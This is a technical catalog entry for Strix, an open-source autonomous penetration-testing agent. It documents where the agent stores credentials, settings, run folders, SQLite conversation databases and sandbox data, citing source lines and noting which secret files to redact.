# strix

Strix (usestrix/strix, PyPI `strix-agent`) is an open-source autonomous penetration-testing agent:
a Python CLI with a Go terminal UI (the TUI), a local web viewer and a `strix cloud` client for the
vendor's managed platform. A root agent spawns sub-agents through the OpenAI Agents SDK; every
agent runs its shell, browser and Python tools in a Docker sandbox container on the operator's
host, and every conversation is kept in one SQLite file per run inside `strix_runs/` under the
directory Strix was started from. Its credentials and settings are under `~/.strix` on every
platform. It has no lineage with another catalog agent, and its parser is not written yet.

## Source and evidence

[usestrix/strix](https://github.com/usestrix/strix), Apache-2.0
([pyproject.toml:6](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/pyproject.toml#L6)),
open source, commit
[`6fd105fb8ed968a7c9f1a9e850c720f64f6e8053`](https://github.com/usestrix/strix/commit/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053)
(2026-12-13), package version 1.8.1
([pyproject.toml:3](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/pyproject.toml#L3)).
The latest release tag is `v1.8.1`, commit
[`0ac7e0ee646a00a29edbd771ef265141e39dc207`](https://github.com/usestrix/strix/commit/0ac7e0ee646a00a29edbd771ef265141e39dc207).
The reviewed commit is ahead of the tag, but the files that hold every path and store named here
(the paths, runner, agents and sessions modules, the report state and writer, the TUI history and
approval modules, the config loader and settings, the auth, identity and update-check modules,
the telemetry modules, the Docker client, the MCP loader, the tool stores, the interface
utilities and `scripts/install.sh`) were fetched raw at the tag on 2026-12-13 and are byte for
byte the same. Every claim is from source at the reviewed commit unless it says otherwise.

The session database and the token counts in `run.json` are written by the OpenAI Agents SDK
(`openai-agents`). Strix requires `openai-agents[litellm]>=0.19.0,<0.20`
([pyproject.toml:36](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/pyproject.toml#L36))
and its lock file pins 0.19.0
([uv.lock:1513-1514](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/uv.lock#L1513-L1514)).
That library was read from source at
[openai/openai-agents-python](https://github.com/openai/openai-agents-python), MIT, commit
[`a2d82707d94bfcf2ffbcc62ea9746c5fb183804f`](https://github.com/openai/openai-agents-python/commit/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f),
the commit the `v0.19.0` tag points to, version 0.19.0
([pyproject.toml:3](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/pyproject.toml#L3)).
A pip or pipx install may resolve a later 0.19.x, which was not read. Some facts rest on pages of
the SQLite site and Python's `pathlib` page, each linked where used.

Strix executes commands: agents run shell, browser and Python tools inside the sandbox container,
which bind-mounts the local source trees named as targets, read-write unless marked read-only
([docker_client.py:268-281](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/docker_client.py#L268-L281),
[session_manager.py:81-94](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/session_manager.py#L81-L94)).

The repository holds `AGENTS.md` at its root, `SKILL.md` files under `skills/` (instructions
for other agents on calling Strix) and the agent's own prompt and skill library under
`strix/agents/prompts/` and `strix/skills/`; all were read as data.

### Observed

- No real install: nothing was installed, built or run; the evidence is the source at the commits
  named under [Source and evidence](#source-and-evidence).

### Source reviews

None.

## Collection

### Per-user storage

Every home path is `Path.home() / ".strix" / ...` with no platform branching, so it is the same on
Linux, macOS and Windows. The `strix|.strix` catalog entry takes the directory whole.

| Path (home-relative, all platforms) | Holds | Written |
| --- | --- | --- |
| `.strix/cli-config.json` | `{"env": {<VARIABLE>: <value>}}`: every Strix setting that was set in the environment, LLM and search API keys included ([loader.py:27](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/loader.py#L27), [loader.py:64-91](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/loader.py#L64-L91)) | at each CLI and TUI start ([main.py:411](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/main.py#L411), [runtime.py:209](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/runtime.py#L209)) |
| `.strix/mcp-servers.json` | a JSON list of MCP servers: `name`, `transport`, `url`, `auth` (`kind`, `token`), `command`, `args`, `env`, `allowed_tools`, `active_tools`, `notes` and timeouts ([loader.py:30](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/mcp/loader.py#L30), [config.py:18-83](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/mcp/config.py#L18-L83)) | by the user; read at each run start |
| `.strix/subscription-auth.json` | ChatGPT subscription OAuth tokens ([codex.py:59-60](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/codex.py#L59-L60)) | `strix auth login chatgpt` and each token refresh |
| `.strix/subscription-auth.lock` | an empty lock file held while a token refresh runs, on hosts with `fcntl` (Linux and macOS) ([codex.py:106-125](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/codex.py#L106-L125)) | first token refresh |
| `.strix/platform-auth.json` | the managed platform's personal API token ([platform_cli.py:34](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/platform_cli.py#L34)) | `strix cloud login` |
| `.strix/viewer-auth.json` | `email`, `token`, `verified_at` of the viewer's email verification ([viewer/auth.py:30](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/viewer/auth.py#L30), [viewer/auth.py:117-120](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/viewer/auth.py#L117-L120)) | viewer email verification |
| `.strix/cli-identity.json` | `client_instance_id` (a UUID4) and `device_name` ([platform_identity.py:14](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/platform_identity.py#L14), [platform_identity.py:44-45](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/platform_identity.py#L44-L45)) | `strix cloud` sign-in |
| `.strix/approval-history/<32 hex>.jsonl` | the action-approval decisions of one run ([Approval history](#approval-history)) | TUI runs with action approvals on |
| `.strix/update-check.json` | `latest_version`, `checked_at` (Unix seconds), `skipped_version` ([update_check.py:43](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/update_check.py#L43), [update_check.py:157-164](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/update_check.py#L157-L164)) | at most once a day |
| `.strix/.seen` | empty marker of a first scan ([_common.py:33-47](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/_common.py#L33-L47)) | first scan start |
| `.strix/bin/strix` (`strix.exe` on Windows) | the PyInstaller one-file binary ([install.sh:73](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/scripts/install.sh#L73), [install.sh:164-168](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/scripts/install.sh#L164-L168)) | `scripts/install.sh`; `strix --update` replaces it in place and on Windows leaves the previous one as `strix.exe.old` ([update_check.py:358-372](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/update_check.py#L358-L372)) |
| `.strix/wallet-npm-cache/` | npm cache of the Stripe Link wallet client ([billing.py:554-558](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cloud/billing.py#L554-L558)) | `strix cloud` credit top-up |

`.strix/.seen` is created whether or not telemetry is on: the `scan_started` event's properties
call `is_first_run()` before the send checks the setting
([posthog.py:67-78](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/posthog.py#L67-L78),
[posthog.py:33-36](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/posthog.py#L33-L36)).
Its modification time is the first scan start on that account.

The installer appends `# strix` and a `PATH` line naming `.strix/bin` to one shell start-up file:
the first that exists among those it lists for the user's `$SHELL` (`.config/fish/config.fish`;
`.zshrc`, `.zshenv` and their `ZDOTDIR` and `XDG_CONFIG_HOME/zsh` forms; `.bashrc`,
`.bash_profile`, `.profile` and the `XDG_CONFIG_HOME/bash` forms; `.ashrc`, `.profile` and
`/etc/profile` for `ash` and `sh`), and only when `.strix/bin` is not already on `PATH`
([install.sh:209-224](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/scripts/install.sh#L209-L224),
[install.sh:225-284](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/scripts/install.sh#L225-L284)).
A pip, pipx or uv install puts the package in that tool's environment instead
([update_check.py:60-78](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/update_check.py#L60-L78)).

Nothing in the TUI writes under the home: the Go binary keeps prompt history in memory
([prompt_history.go:3-13](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/internal/app/prompt_history.go#L3-L13)),
and the viewer's browser storage holds only the sidebar width, its collapsed state and a
dismissed notice
([Sidebar.tsx:103-112](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/viewer/frontend/src/components/Sidebar.tsx#L103-L112),
[TrustToast.tsx:13-23](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/viewer/frontend/src/components/TrustToast.tsx#L13-L23)).

#### Approval history

`.strix/approval-history/` (mode 0700) holds one append-only file per run, named by the first 32
hex digits of the SHA-256 of the run folder's resolved absolute path
([approval_history.py:17-36](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/approval_history.py#L17-L36)).
It is kept in the home on purpose, out of the sandbox's reach
([approval_history.py:15-16](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/approval_history.py#L15-L16)).
Only the TUI writes it, for `resolved` and `blocked` events
([runtime.py:290-321](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/runtime.py#L290-L321)),
and only when action approvals are on (`STRIX_ACTION_APPROVALS`, off by default)
([settings.py:171](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L171)).
The record is under [Approval history records](#approval-history-records).

#### Run folders

A scan writes `strix_runs/<run name>/` under the working directory of the `strix` process, not
under the home
([paths.py:8-28](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/paths.py#L8-L28),
[runner.py:324-332](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L324-L332)).
The run name is the first target's host name, IP address, repository name, folder name or spec
name, lowered, with every run of other characters turned into `-` and cut to 32 characters, plus
an underscore and four hex digits
([utils.py:468-531](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/utils.py#L468-L531),
[scan_setup.py:265](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/scan_setup.py#L265)),
so the folder name itself names the target. A run started through the library with no name is
`scan-<8 hex>`
([runner.py:321-322](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L321-L322)).
`strix --resume <name>` and `strix view` look for runs under the current directory only
([cli_args.py:322-335](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cli_args.py#L322-L335)).

| Path under `strix_runs/<run>/` | Holds | Source |
| --- | --- | --- |
| `run.json` | the run record, rewritten whole at each save | [writer.py:132-136](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/writer.py#L132-L136), [scan_setup.py:333-362](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/scan_setup.py#L333-L362) |
| `strix.log` | the DEBUG log of the `strix` and `openai.agents` loggers, appended across resumes | [logging.py:67](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/logging.py#L67), [logging.py:161-198](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/logging.py#L161-L198) |
| `.state/agents.db` (with `-wal` and `-shm`) | the SQLite session store: every agent's conversation | [runner.py:331-332](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L331-L332), [sessions.py:43-45](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/sessions.py#L43-L45) |
| `.state/agents.json` | the agent graph snapshot | [agents.py:736-811](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L736-L811) |
| `.state/todos.json`, `.state/notes.json`, `.state/test_objects.json`, `.state/threat_models.json`, `.state/coverage.json` | the agents' tool stores | [todo/tools.py:43](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/todo/tools.py#L43), [notes/tools.py:57](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/notes/tools.py#L57), [test_objects/tools.py:58](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/test_objects/tools.py#L58), [threat_model/tools.py:216](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/threat_model/tools.py#L216), [coverage/tools.py:77](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/coverage/tools.py#L77) |
| `vulnerabilities.json`, `vulnerabilities.csv`, `vulnerabilities/vuln-NNNN.md` | the findings, as JSON, an index and one Markdown file each | [writer.py:148-189](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/writer.py#L148-L189) |
| `penetration_test_report.md` | the final report | [writer.py:139-145](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/writer.py#L139-L145) |
| `findings.sarif` | SARIF 2.1.0 of the findings, written even when empty | [state.py:879-894](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L879-L894), [sarif.py:336-351](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/sarif.py#L336-L351) |
| `coverage.json` | the coverage ledger as a report document | [coverage.py:45](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/coverage.py#L45), [coverage.py:443-446](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/coverage.py#L443-L446) |
| `test_objects.csv` | what the test created on the target, appended | [test_objects/tools.py:87-109](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/test_objects/tools.py#L87-L109) |

Most writes go through a sibling temporary file `.<name>.<random>.tmp` and a rename
([writer.py:201-220](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/writer.py#L201-L220),
[agents.py:796-811](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L796-L811)),
so a crash can leave such files beside the store. `agents.db` sits in the working directory,
which is often the project under test and may be a folder the sandbox mounts; nothing under the
home records where the run folder is
([Where the project path is recorded](#where-the-project-path-is-recorded)).

#### Docker sandbox

Strix declares no named volume and ships no Compose file (`containers/` holds a Dockerfile and
an entry script, and the tree has no `volumes:`), so it has no `DOCKER_VOLUMES` line. The sandbox
is one container per scan from `ghcr.io/usestrix/strix-sandbox:1.4.2` (`STRIX_IMAGE`)
([settings.py:212-215](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L212-L215)),
created with no name, so Docker names it
([docker_client.py:220-225](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/docker_client.py#L220-L225)).
Each local target is a bind mount at `/workspace/<subdir>`
([session_manager.py:46](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/session_manager.py#L46),
[session_manager.py:81-94](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/session_manager.py#L81-L94));
everything else the agents write under `/workspace`, oversized tool output and browser
screenshots among it, is in the container's writable layer
([runner.py:471-479](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L471-L479),
[Dockerfile:127](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/containers/Dockerfile#L127)).
The container's console log uses the `json-file` driver capped at 50 MB times 3 files
(`STRIX_SANDBOX_LOG_MAX_SIZE`, `STRIX_SANDBOX_LOG_MAX_FILE`)
([docker_client.py:120-137](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/docker_client.py#L120-L137)).
Labels `strix-run-id` and `strix-run-type` are added only from the variables `STRIX_RUN_ID` and
`STRIX_RUN_TYPE`
([docker_client.py:140-150](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/docker_client.py#L140-L150)),
which no file in the repository sets. At the end of a run Strix kills the container
([docker_client.py:306-320](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/docker_client.py#L306-L320))
and the SDK's `delete` then removes it
([docker.py:1500-1529](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/sandbox/sandboxes/docker.py#L1500-L1529)),
so after a normal end its writable layer and its log are gone. The Caido proxy that records the
agents' HTTP traffic that passes through it (not all of their traffic; see
[Network defaults](#network-defaults)) runs inside that container
([caido_bootstrap.py:3-7](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/caido_bootstrap.py#L3-L7)),
so its history goes with the container. None of the container's files is collected.

#### Scratch directories

`<tmp>` is Python's `tempfile.gettempdir()`, under the home only on Windows
(`AppData/Local/Temp`). None of these is collected.

- `<tmp>/strix_repos/<run name>/<repo>`: each repository target is cloned here and not removed
  ([utils.py:1560-1594](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/utils.py#L1560-L1594));
  `run.json` `targets_info[].details.cloned_repo_path` names it
  ([scan_setup.py:270-275](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/scan_setup.py#L270-L275)).
- `<tmp>/strix_api_specs/<run name>/` and
  `<tmp>/strix_api_specs/fetched/<id>.postman_collection.json`: staged API specs, the second a
  collection fetched with the operator's Postman key; not removed in the code read
  ([utils.py:1509-1535](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/utils.py#L1509-L1535)).
- `<tmp>/strix-source-*.zip`: the source archive `strix cloud` uploads, removed after the upload
  ([source_upload.py:228](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cloud/source_upload.py#L228),
  [source_upload.py:345](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cloud/source_upload.py#L345)).
- `<tmp>/strix-wallet-*`: removed when the wallet command ends
  ([billing.py:585](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cloud/billing.py#L585)).
- `<tmp>/_MEI*`: the one-file binary unpacks itself here at each start, as PyInstaller does when
  the spec sets no `runtime_tmpdir`
  ([strix.spec:274](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix.spec#L274)),
  and a killed process leaves it.
- The installer's `mktemp -d` download folder, removed when the install succeeds
  ([install.sh:150-172](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/scripts/install.sh#L150-L172)).

#### Relocation variables

| Variable | Moves | Replaces | Table agent |
| --- | --- | --- | --- |
| `STRIX_MCP_CONFIG` | the MCP server list ([loader.py:30-44](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/mcp/loader.py#L30-L44)) | `.strix/mcp-servers.json` | `strix` |

These command-line flags move a file and so leave their value in shell history, a wrapper script or
the process command line rather than in a start-up file: `--config PATH` reads and writes the
settings in place of `.strix/cli-config.json`
([cli_args.py:267-271](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cli_args.py#L267-L271),
[cli_args.py:347-348](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cli_args.py#L347-L348),
[loader.py:56-73](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/loader.py#L56-L73)),
and `--mcp-config PATH` sets `STRIX_MCP_CONFIG` for the process
([cli_args.py:350-356](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cli_args.py#L350-L356)).
`STRIX_SKILLS_DIR` and `--skills-dir` add skill folders the run reads, an input and not a store
([cli_args.py:358-368](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cli_args.py#L358-L368)).
No variable moves `.strix` itself, which follows the home (`HOME`, or `USERPROFILE` on Windows,
through `Path.home()`; [pathlib](https://docs.python.org/3/library/pathlib.html#pathlib.Path.home),
fetched 2026-12-13), and no variable moves the run folder, which follows the working directory.
Strix uses no `XDG_*` variable, `platformdirs` or `appdirs`.

### Credentials

Each file below but `.strix/mcp-servers.json`, which the user writes and Strix only reads
([loader.py:116](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/mcp/loader.py#L116)),
is written through `write_secret_text()`, mode 0600, via a sibling `<name>.json.tmp` that is
renamed over the file; if the temporary file cannot be removed after a failure, it stays and still
holds the secret
([secret_files.py:15-48](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/utils/secret_files.py#L15-L48)).
The secret globs are `.strix/cli-config.json`, `.strix/mcp-servers.json`,
`.strix/platform-auth.json`, `.strix/subscription-auth.json` and `.strix/viewer-auth.json`, and
`.strix/*.json.tmp` for the left-over copies.

- `.strix/cli-config.json`: `LLM_API_KEY` or `OPENAI_API_KEY`, `LLM_API_BASE`,
  `LLM_EXTRA_HEADERS`, `DEDUPE_LLM_API_KEY`, `ACTION_APPROVAL_API_KEY`, `PERPLEXITY_API_KEY`,
  `EXA_API_KEY` and `POSTMAN_API_KEY` when they were set in the environment
  ([settings.py:44-66](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L44-L66),
  [settings.py:149-153](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L149-L153),
  [settings.py:180](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L180),
  [settings.py:235-263](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L235-L263)).
- `.strix/subscription-auth.json`: `{"codex": {"type": "oauth", "provider": "codex", "access",
  "refresh", "account_id", "expires_at"}}`, a ChatGPT OAuth pair, the ChatGPT account id and an
  expiry in Unix seconds
  ([codex.py:88-91](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/codex.py#L88-L91),
  [codex.py:258-265](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/codex.py#L258-L265)).
- `.strix/platform-auth.json`: the server's login response with `api_token` and `email`, plus
  `app_url` and `requested_scopes`
  ([platform_cli.py:65-79](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/platform_cli.py#L65-L79),
  [platform_cli.py:355-378](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/platform_cli.py#L355-L378));
  the other keys come from the server and are not in the source.
- `.strix/viewer-auth.json`: the relay `token` and the user's `email`.
- `.strix/mcp-servers.json`: bearer `token` values and `env` maps of the MCP servers.

`.strix/approval-history/*.jsonl` holds whole commands and request bodies the agent asked to run
([approval_history.py:29](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/approval_history.py#L29)),
evidence that can quote a secret, so it is listed in [Secrets](#secrets).
`.strix/cli-identity.json` is not a credential: it is written the same 0600 way and holds an
identity, not a key.

Identity values to redact: the target host names and IP addresses in run folder names, `run.json`
and every store; `cli-identity.json` `client_instance_id` and `device_name`; the e-mail addresses
above; the ChatGPT `account_id`. Strix reads no credential file of another tool: the ChatGPT
sign-in uses Codex's OAuth client id and originator but its own file
([codex.py:39-51](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/codex.py#L39-L51)).
`STRIX_API_TOKEN` and the `MPPX_*` wallet variables are read from the environment only.

### Exclusions

- `.strix/bin`: the one-file binary, tens of megabytes, and its `.new` and `.old` copies.
- `.strix/wallet-npm-cache`: an npm cache.

Neither holds a credential file.

### Project-local files

The `strix|strix_runs` project catalog entry collects `strix_runs/` whole
([Run folders](#run-folders)) from every project that another agent's state or the `-p` option
names, since Strix records no project path of its own under the home. The home catalog line
`strix|strix_runs` collects `~/strix_runs`, which holds the runs started in the home. A
`strix_runs` folder in any other directory that no source names is not collected.

Also read inside a project, not written: `.strixignore` in a source tree `strix cloud` uploads
([source_upload.py:663](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cloud/source_upload.py#L663)).
When a scanned project has `.git`, `.agents` or `.codex` at its top, the sandbox mounts each of
them read-only over the writable tree, so the agents cannot change them
([session_manager.py:48](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/session_manager.py#L48),
[session_manager.py:242-257](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/session_manager.py#L242-L257));
every other file of a scanned project can be written by the agents.

### Where the project path is recorded

Nowhere under the home. Inside a run, `run.json` records the scanned folders
(`local_sources[].source_path`, `targets_info[].details.target_path`, `workspace_mount`)
([scan_setup.py:338-361](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/scan_setup.py#L338-L361)),
and the run folder's parent is the start directory. The approval history file name is a one-way
hash of the run folder's path, so it joins a run found by other means but cannot lead to it.

## Parsing

### Transcript stores

- `strix_runs/<run>/.state/agents.db`: one SQLite file per run holding every agent's
  conversation, one session per agent, keyed by agent id
  ([sessions.py:43-45](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/sessions.py#L43-L45),
  [runner.py:722](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L722),
  [execution.py:1226](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/execution.py#L1226)).
  The SDK writes it; Strix opens a connection per operation
  ([sessions.py:27-40](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/sessions.py#L27-L40)).
  The SDK sets `PRAGMA journal_mode=WAL` when it creates the schema
  ([sqlite_session.py:79-84](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/memory/sqlite_session.py#L79-L84)),
  and WAL mode stays set in the file
  ([SQLite: Persistence of WAL mode](https://www.sqlite.org/wal.html#persistence_of_wal_mode),
  fetched 2026-12-13), so the newest rows can be only in `agents.db-wal`: the parser reads it
  with `agents.db-shm`. Strix's own reader opens the database read-only
  ([history.py:27-37](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/history.py#L27-L37)).
- `strix_runs/<run>/.state/agents.json`: who each agent is, its parent, task and status.
- `strix_runs/<run>/run.json`: the run's opening instruction, targets, status, times and usage.
- `.strix/approval-history/<hash>.jsonl`: the approval decisions of a TUI run.
